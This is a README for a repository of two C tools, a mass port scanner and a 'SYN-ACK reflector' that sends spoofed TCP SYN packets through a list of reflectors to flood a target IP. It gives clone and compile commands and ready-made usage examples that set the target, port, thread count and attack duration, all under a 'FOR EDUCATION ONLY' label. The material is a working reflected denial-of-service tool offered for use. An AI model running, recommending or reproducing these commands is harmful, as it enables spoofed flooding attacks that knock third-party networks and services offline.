# FOR EDUCATION ONLY 
## 🛠️ System Requirements
*   **OS:** Linux (Ubuntu, Debian, CentOS, etc.)
*   **Compiler:** `gcc`
*   **Privileges:** Root or `sudo` access is required (specifically for `synack` due to raw socket usage).

## 📥 Installation & Compilation

1. Clone the repository and navigate into the directory:
   ```bash
   git clone https://github.com/Quanhihi/tcpamp.git
   cd tcpamp
   ```

2. Compile the source code into executable binaries:
   ```bash
   # Compile the port scanner
   gcc -O3 -pthread -o scan scan.c

   # Compile the SYN-ACK packet engine
   gcc -O3 -pthread -o synack synack.c
   ```

## 🚀 Usage Instructions

### 1. `scan` (High-Performance Port Scanner)
Used to scan IP ranges and discover open ports. Does not require root privileges.

**Syntax:**
```bash
./scan <IP_Range> <Ports> <Threads> <Output_File> [Timeout_ms]
```

**Example:** Scan a specific IP range for ports 80 and 443 using 200 threads:
```bash
./scan 0.0.0.0/16 80,443 200 list.txt 1000
```

### 2. `synack` (TCP SYN-ACK reflector)
Used to send raw TCP SYN packets (spoofed). **Requires root privileges** and a network that allows IP spoofing.

**Syntax:**
```bash
sudo ./synack <Target_IP> <Target_Port> <Reflector_File> <Threads> <Duration_in_Seconds>
```

**Example:** Target IP `1.2.3.4` on port `80`, using `list.txt` as reflectors, 50 threads, running for 300 seconds:
```bash
sudo ./synack 1.2.3.4 14445 list.txt 50 300
```

   
